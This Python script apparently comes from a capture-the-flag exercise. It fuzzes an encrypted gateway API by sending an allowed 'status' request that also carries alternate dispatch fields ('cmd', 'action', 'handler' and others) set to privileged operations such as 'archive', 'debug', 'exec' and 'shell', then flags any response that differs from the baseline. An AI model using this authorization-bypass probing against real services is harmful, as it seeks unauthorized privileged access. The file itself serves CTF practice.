#!/usr/bin/env python3
"""Test allowlist-vs-dispatch field mismatch in gateway plaintext:
   send {"op":"status", "args":{}, "<altfield>": "<privileged op>"} and see if the
   response differs from the normal status response (i.e., alt field was used for dispatch).
"""
import sys, json, os, base64, time
sys.path.insert(0, '/home/thinh/ctf/bypassctf/scratch/73')
import gw

ALT_FIELDS = ["operation","handler","action","cmd","command","method","name","op_name","func",
              "type","call","do","run","api","endpoint","route","task","job","mode","request",
              "dispatch","target","tool","function","query","opcode","operation_name","opName"]
PRIV_OPS = ["archive","read","debug","exec","operator","flag","read_file","shell"]

def call_pt(g, pt):
    # encrypt custom plaintext with proper seq handling
    g.seq += 1
    seq = g.seq
    iv = os.urandom(12)
    data = gw.cj(pt)
    out = g.key.encrypt(iv, data, g.aad(seq))
    env = {"sid": g.sid, "seq": seq, "iv": base64.b64encode(iv).decode(),
           "ct": base64.b64encode(out[:-16]).decode(), "tag": base64.b64encode(out[-16:]).decode()}
    st, hd, body = g.gateway_raw(env)
    if st != 200:
        return {"_status": st, "_body": body.decode(errors="replace")[:200]}
    j = json.loads(body)
    if "error" in j:
        return {"_status": st, "_json": j}
    buf = base64.b64decode(j["ct"]) + base64.b64decode(j["tag"])
    pt2 = g.key.decrypt(base64.b64decode(j["iv"]), buf, g.aad(j["seq"]))
    return json.loads(pt2)

def main():
    g = gw.Gateway(); g.boot()
    baseline = call_pt(g, {"op": "status", "args": {}})
    print("baseline keys:", sorted(baseline.keys()) if isinstance(baseline, dict) else baseline, flush=True)
    time.sleep(0.5)
    diffs = 0
    for f in ALT_FIELDS:
        for priv in ["archive", "debug"]:
            pt = {"op": "status", "args": {}, f: priv}
            try:
                r = call_pt(g, pt)
            except Exception as e:
                r = {"_exc": str(e)}
            s = json.dumps(r)
            if '"channel": "ga"' not in s:
                print("DIFF field", f, "->", priv, s[:250], flush=True); diffs += 1
            time.sleep(0.45)
    # also try alt field while op is a privileged name and alt is an allowed one
    for f in ["operation", "action", "cmd"]:
        pt = {"op": "archive", "args": {}, f: "status"}
        r = call_pt(g, pt); s = json.dumps(r)
        if '"bad envelope"' not in s:
            print("DIFF rev field", f, s[:250], flush=True); diffs += 1
        time.sleep(0.45)
    print("done diffs:", diffs, flush=True)

if __name__ == '__main__':
    main()
